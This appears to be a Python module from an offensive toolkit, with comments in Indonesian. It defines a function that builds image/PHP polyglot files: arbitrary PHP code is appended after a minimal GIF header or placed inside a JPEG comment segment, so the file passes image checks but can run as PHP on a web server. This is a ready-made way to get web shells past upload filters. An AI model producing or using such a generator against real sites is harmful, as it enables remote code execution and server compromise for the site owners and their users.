# payloads/polyglot.py
import os

def create_polyglot(php_code: str, format_type: str = "gif") -> bytes:
    """
    Membuat file Polyglot yang valid sebagai gambar, tapi bisa dieksekusi sebagai PHP.
    """
    php_bytes = php_code.encode('utf-8')
    
    if format_type == "gif":
        # Header minimal GIF 1x1 transparan
        header = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;"
        return header + b"\n" + php_bytes
        
    elif format_type == "jpeg":
        # Header minimal JPEG (SOI + APP0 + Komentar)
        # Kita selipin payload PHP di dalam komentar JPEG (COM marker: FF FE)
        length = len(php_bytes) + 2
        header = b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x01\x00H\x00H\x00\x00"
        comment_marker = b"\xff\xfe" + length.to_bytes(2, byteorder='big')
        # Akhir file JPEG
        footer = b"\xff\xd9"
        
        return header + comment_marker + php_bytes + footer
        
    else:
        raise ValueError("Format tidak didukung. Gunakan 'gif' atau 'jpeg'.")